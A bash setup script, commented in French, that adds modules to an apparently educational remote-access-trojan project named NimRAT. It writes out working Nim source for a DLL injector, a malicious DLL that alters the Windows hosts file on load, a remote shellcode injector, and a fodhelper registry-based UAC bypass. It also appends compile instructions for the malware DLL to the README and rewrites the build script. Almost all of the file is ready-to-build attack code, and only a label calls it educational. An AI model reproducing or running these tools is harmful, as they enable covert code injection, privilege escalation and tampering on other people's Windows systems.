#!/bin/bash

# ============================================================================
# Script d'ajout des modules avancés à NimRAT
# Exécuter depuis : ~/projets-git/nimrat-educational/
# ============================================================================

set -e

echo "🚀 Adding advanced modules to NimRAT..."
echo ""

# Vérifier qu'on est dans le bon dossier
if [ ! -f "README.md" ] || [ ! -d "src" ]; then
    echo "❌ Error: Run this script from nimrat-educational/ directory"
    echo ""
    echo "Usage:"
    echo "  cd ~/projets-git/nimrat-educational"
    echo "  bash add_modules.sh"
    exit 1
fi

# ============================================================================
# MODULE 5 : DLL INJECTION
# ============================================================================
echo "📝 Creating Module 5: DLL Injection..."
cat > src/05_injection/dll_inject.nim << 'EOF'
# ============================================================================
# MODULE 5 : DLL INJECTION
# ============================================================================
# Description : Injection de DLL dans un processus cible
# Difficulté  : ⭐⭐⭐⭐⭐ Expert
# Prérequis   : Droits administrateur, winim library
# Technique   : MITRE ATT&CK T1055.001 (Process Injection - DLL)
# ============================================================================

import winim/lean
import os, strutils

# ----------------------------------------------------------------------------
# FONCTION : Trouver le PID d'un processus par nom
# ----------------------------------------------------------------------------
proc findProcessPID(processName: string): DWORD =
  ## Recherche le PID d'un processus par son nom
  
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
  if snapshot == INVALID_HANDLE_VALUE:
    echo "[-] Failed to create snapshot"
    return 0
  
  var pe: PROCESSENTRY32
  pe.dwSize = sizeof(PROCESSENTRY32).DWORD
  var foundPID: DWORD = 0
  
  if Process32First(snapshot, addr pe) != 0:
    while true:
      let exeName = $cast[cstring](addr pe.szExeFile[0])
      if exeName.toLowerAscii() == processName.toLowerAscii():
        foundPID = pe.th32ProcessID
        break
      if Process32Next(snapshot, addr pe) == 0:
        break
  
  CloseHandle(snapshot)
  return foundPID

# ----------------------------------------------------------------------------
# FONCTION : Injecter une DLL dans un processus
# ----------------------------------------------------------------------------
proc injectDLL(targetPID: DWORD, dllPath: string): bool =
  ## Injecte une DLL dans le processus cible
  
  echo "[*] Target PID: ", targetPID
  echo "[*] DLL Path: ", dllPath
  
  if not fileExists(dllPath):
    echo "[-] DLL not found: ", dllPath
    return false
  
  # 1. Ouvrir le processus cible
  echo "[*] Opening target process..."
  let hProcess = OpenProcess(
    PROCESS_CREATE_THREAD or PROCESS_QUERY_INFORMATION or 
    PROCESS_VM_OPERATION or PROCESS_VM_WRITE or PROCESS_VM_READ,
    FALSE,
    targetPID
  )
  
  if hProcess == 0:
    echo "[-] Failed to open process (Error: ", GetLastError(), ")"
    echo "[-] Try running as Administrator"
    return false
  
  echo "[+] Process opened successfully"
  
  # 2. Allouer de la mémoire
  let dllPathSize = SIZE_T((len(dllPath) + 1) * sizeof(char))
  
  echo "[*] Allocating memory in target process..."
  let remoteMem = VirtualAllocEx(
    hProcess, nil, dllPathSize,
    MEM_COMMIT or MEM_RESERVE,
    PAGE_READWRITE
  )
  
  if remoteMem == nil:
    echo "[-] Failed to allocate memory"
    CloseHandle(hProcess)
    return false
  
  echo "[+] Memory allocated at: 0x", toHex(cast[int](remoteMem))
  
  # 3. Écrire le chemin de la DLL
  echo "[*] Writing DLL path to remote memory..."
  var bytesWritten: SIZE_T
  
  if WriteProcessMemory(
    hProcess, remoteMem,
    unsafeAddr dllPath[0],
    dllPathSize,
    addr bytesWritten
  ) == 0:
    echo "[-] Failed to write memory"
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
    CloseHandle(hProcess)
    return false
  
  echo "[+] Wrote ", bytesWritten, " bytes"
  
  # 4. Obtenir LoadLibraryA
  echo "[*] Getting LoadLibraryA address..."
  let kernel32 = GetModuleHandleA("kernel32.dll")
  let loadLibAddr = GetProcAddress(kernel32, "LoadLibraryA")
  
  if loadLibAddr == nil:
    echo "[-] Failed to get LoadLibraryA"
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
    CloseHandle(hProcess)
    return false
  
  echo "[+] LoadLibraryA at: 0x", toHex(cast[int](loadLibAddr))
  
  # 5. Créer thread distant
  echo "[*] Creating remote thread..."
  var threadId: DWORD
  let hThread = CreateRemoteThread(
    hProcess, nil, 0,
    cast[LPTHREAD_START_ROUTINE](loadLibAddr),
    remoteMem, 0,
    addr threadId
  )
  
  if hThread == 0:
    echo "[-] Failed to create thread"
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
    CloseHandle(hProcess)
    return false
  
  echo "[+] Thread created (ID: ", threadId, ")"
  
  WaitForSingleObject(hThread, INFINITE)
  
  CloseHandle(hThread)
  VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE)
  CloseHandle(hProcess)
  
  echo "[+] DLL injected successfully!"
  return true

# ----------------------------------------------------------------------------
# FONCTION : Lister les processus
# ----------------------------------------------------------------------------
proc listProcesses() =
  echo "\n" & "=" .repeat(60)
  echo "RUNNING PROCESSES"
  echo "=" .repeat(60)
  
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
  var pe: PROCESSENTRY32
  pe.dwSize = sizeof(PROCESSENTRY32).DWORD
  
  if Process32First(snapshot, addr pe) != 0:
    echo "PID\t\tProcess Name"
    echo "-" .repeat(60)
    while true:
      let exeName = $cast[cstring](addr pe.szExeFile[0])
      echo pe.th32ProcessID, "\t\t", exeName
      if Process32Next(snapshot, addr pe) == 0:
        break
  
  CloseHandle(snapshot)
  echo "=" .repeat(60) & "\n"

# ============================================================================
# MAIN
# ============================================================================
when isMainModule:
  echo "\n" & "=" .repeat(60)
  echo "  NIMRAT - DLL Injection Module"
  echo "  Educational purposes only - v1.0"
  echo "=" .repeat(60) & "\n"
  
  echo "Options:"
  echo "  1) Inject DLL into process by name"
  echo "  2) Inject DLL into process by PID"
  echo "  3) List running processes"
  echo "  4) Exit"
  echo ""
  
  stdout.write("Choose option [1-4]: ")
  let choice = readLine(stdin)
  
  case choice
  of "1":
    echo ""
    stdout.write("Target process name (e.g., notepad.exe): ")
    let processName = readLine(stdin)
    stdout.write("DLL path (e.g., C:\\malware.dll): ")
    let dllPath = readLine(stdin)
    
    echo "\n[*] Searching for process: ", processName
    let pid = findProcessPID(processName)
    
    if pid == 0:
      echo "[-] Process not found"
    else:
      echo "[+] Found PID: ", pid
      echo ""
      if injectDLL(pid, dllPath):
        echo "\n[+] Success!"
      else:
        echo "\n[-] Failed"
  
  of "2":
    echo ""
    stdout.write("Target PID: ")
    let pidStr = readLine(stdin)
    let pid = DWORD(parseInt(pidStr))
    stdout.write("DLL path: ")
    let dllPath = readLine(stdin)
    echo ""
    if injectDLL(pid, dllPath):
      echo "\n[+] Success!"
    else:
      echo "\n[-] Failed"
  
  of "3":
    listProcesses()
  
  of "4":
    echo "\n[*] Exiting..."
  
  else:
    echo "\n[-] Invalid choice"
  
  echo ""
EOF

# ============================================================================
# MODULE 5 : MALWARE DLL
# ============================================================================
echo "📝 Creating Module 5: Malware DLL..."
cat > src/05_injection/malware_dll.nim << 'EOF'
# ============================================================================
# MODULE 5 : MALICIOUS DLL EXAMPLE
# ============================================================================
# Compile: nim c --app:lib -d:release -d:mingw --os:windows ...
# ============================================================================

import winim/lean
import os

proc maliciousPayload() =
  try:
    # Exemple: Créer fichier marqueur
    let markerPath = r"C:\Users\Public\dll_injected.txt"
    writeFile(markerPath, "DLL injected successfully!")
    
    # Exemple: Modifier hosts
    let hostsPath = r"C:\Windows\System32\drivers\etc\hosts"
    let malicious = "\n127.0.0.1  injected-site.com\n"
    let original = readFile(hostsPath)
    writeFile(hostsPath, original & malicious)
  except:
    discard

proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL {.stdcall, exportc, dynlib.} =
  case fdwReason
  of DLL_PROCESS_ATTACH:
    maliciousPayload()
  else:
    discard
  return TRUE
EOF

# ============================================================================
# MODULE 5 : SHELLCODE INJECTION
# ============================================================================
echo "📝 Creating Module 5: Shellcode Injection..."
cat > src/05_injection/shellcode_inject.nim << 'EOF'
# ============================================================================
# MODULE 5 : SHELLCODE INJECTION
# ============================================================================

import winim/lean
import strutils

# Shellcode exemple (MessageBox)
const SHELLCODE = [
  byte 0xfc, 0x48, 0x83, 0xe4, 0xf0
]

proc findProcessPID(processName: string): DWORD =
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
  var pe: PROCESSENTRY32
  pe.dwSize = sizeof(PROCESSENTRY32).DWORD
  var foundPID: DWORD = 0
  
  if Process32First(snapshot, addr pe) != 0:
    while true:
      let exeName = $cast[cstring](addr pe.szExeFile[0])
      if exeName.toLowerAscii() == processName.toLowerAscii():
        foundPID = pe.th32ProcessID
        break
      if Process32Next(snapshot, addr pe) == 0:
        break
  
  CloseHandle(snapshot)
  return foundPID

proc injectShellcode(targetPID: DWORD): bool =
  echo "[*] Target PID: ", targetPID
  
  let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPID)
  if hProcess == 0:
    echo "[-] Failed to open process"
    return false
  
  let remoteMem = VirtualAllocEx(
    hProcess, nil,
    SIZE_T(len(SHELLCODE)),
    MEM_COMMIT or MEM_RESERVE,
    PAGE_EXECUTE_READWRITE
  )
  
  if remoteMem == nil:
    echo "[-] Failed to allocate memory"
    CloseHandle(hProcess)
    return false
  
  var written: SIZE_T
  WriteProcessMemory(hProcess, remoteMem, unsafeAddr SHELLCODE[0], SIZE_T(len(SHELLCODE)), addr written)
  
  var threadId: DWORD
  let hThread = CreateRemoteThread(hProcess, nil, 0, cast[LPTHREAD_START_ROUTINE](remoteMem), nil, 0, addr threadId)
  
  WaitForSingleObject(hThread, INFINITE)
  CloseHandle(hThread)
  CloseHandle(hProcess)
  
  echo "[+] Shellcode executed!"
  return true

when isMainModule:
  echo "\n=== Shellcode Injection ===\n"
  stdout.write("Target process: ")
  let processName = readLine(stdin)
  
  let pid = findProcessPID(processName)
  if pid == 0:
    echo "[-] Process not found"
  else:
    echo "[+] Found PID: ", pid
    discard injectShellcode(pid)
EOF

# ============================================================================
# MODULE 6 : UAC BYPASS
# ============================================================================
echo "📝 Creating Module 6: UAC Bypass..."
mkdir -p src/06_privesc

cat > src/06_privesc/uac_bypass.nim << 'EOF'
# ============================================================================
# MODULE 6 : UAC BYPASS
# ============================================================================

import os, osproc, winim/lean

proc isAdmin(): bool =
  try:
    let testFile = r"C:\Windows\System32\test_admin.tmp"
    writeFile(testFile, "test")
    removeFile(testFile)
    return true
  except:
    return false

proc bypassUACFodhelper(payload: string): bool =
  echo "[*] UAC Bypass via fodhelper.exe"
  
  try:
    let regKey = r"HKCU\Software\Classes\ms-settings\Shell\Open\command"
    discard execShellCmd("reg add \"" & regKey & "\" /f")
    discard execShellCmd("reg add \"" & regKey & "\" /ve /d \"" & payload & "\" /f")
    discard execShellCmd("reg add \"" & regKey & "\" /v DelegateExecute /f")
    echo "[+] Registry keys created"
    
    echo "[*] Launching fodhelper.exe..."
    discard execShellCmd("start fodhelper.exe")
    
    sleep(2000)
    discard execShellCmd("reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f")
    
    echo "[+] UAC bypass executed"
    return true
  except Exception as e:
    echo "[-] Error: ", e.msg
    return false

when isMainModule:
  echo "\n=== UAC Bypass Module ===\n"
  
  if isAdmin():
    echo "[+] Already admin"
  else:
    echo "[*] Running as standard user"
    let currentExe = getAppFilename()
    let payload = "\"" & currentExe & "\""
    
    if bypassUACFodhelper(payload):
      echo "\n[+] Bypass successful!"
    else:
      echo "\n[-] Bypass failed"
EOF

# ============================================================================
# MISE À JOUR DU README
# ============================================================================
echo "📝 Updating README.md..."
cat >> README.md << 'READMEEOF'

---

## 🔥 Modules Avancés Ajoutés

### Module 5 : DLL & Shellcode Injection ⭐⭐⭐⭐⭐

**Fichiers**:
- `src/05_injection/dll_inject.nim` - Injecteur DLL
- `src/05_injection/malware_dll.nim` - DLL malveillante
- `src/05_injection/shellcode_inject.nim` - Injection shellcode

**Compilation DLL**:
```bash
nim c --app:lib -d:release -d:mingw --os:windows \
  --gcc.exe:x86_64-w64-mingw32-gcc \
  --gcc.linkerexe:x86_64-w64-mingw32-gcc \
  -o:builds/malware.dll \
  src/05_injection/malware_dll.nim
```

**Technique**: MITRE T1055.001, T1055.002

---

### Module 6 : UAC Bypass ⭐⭐⭐⭐

**Fichier**: `src/06_privesc/uac_bypass.nim`

Bypass UAC via fodhelper.exe (Windows 10)

**Technique**: MITRE T1548.002

---

## ⚠️ Note Importante

Les modules 5 et 6 nécessitent la bibliothèque **winim**.

Installation:
```bash
nimble install winim
```

READMEEOF

# ============================================================================
# MISE À JOUR BUILD_ALL
# ============================================================================
echo "📝 Updating build_all.sh..."
cat > build_all.sh << 'EOF'
#!/bin/bash

echo "🔨 Building all NimRAT modules..."
echo ""

MODULES=(
    "01_basics system_recon"
    "02_persistence registry_persist"
    "02_persistence hosts_hijack"
    "03_evasion anti_vm"
    "04_network simple_beacon"
    "05_injection dll_inject"
    "05_injection shellcode_inject"
    "06_privesc uac_bypass"
)

FAILED=0
SUCCESS=0

for module in "${MODULES[@]}"; do
    read -r mod file <<< "$module"
    echo "Building: $file..."
    if ./build.sh "$mod" "$file" > /dev/null 2>&1; then
        echo "  ✅ $file"
        SUCCESS=$((SUCCESS + 1))
    else
        echo "  ❌ $file FAILED"
        FAILED=$((FAILED + 1))
    fi
done

echo ""
echo "===================="
echo "Build Summary:"
echo "  ✅ Success: $SUCCESS"
echo "  ❌ Failed: $FAILED"
echo "===================="
echo ""
echo "⚠️  Note: To build malware.dll:"
echo "  nim c --app:lib -d:release -d:mingw --os:windows \\"
echo "    --gcc.exe:x86_64-w64-mingw32-gcc \\"
echo "    --gcc.linkerexe:x86_64-w64-mingw32-gcc \\"
echo "    -o:builds/malware.dll \\"
echo "    src/05_injection/malware_dll.nim"
EOF

chmod +x build_all.sh

echo ""
echo "✅ Advanced modules added successfully!"
echo ""
echo "📦 New modules created:"
echo "  - DLL Injection (dll_inject.nim)"
echo "  - Malware DLL (malware_dll.nim)"
echo "  - Shellcode Injection (shellcode_inject.nim)"
echo "  - UAC Bypass (uac_bypass.nim)"
echo ""
echo "📚 README.md updated"
echo ""
echo "🚀 Next steps:"
echo "  1. Install winim: nimble install winim"
echo "  2. Rebuild all: ./build_all.sh"
echo "  3. Read updated README.md"
echo ""
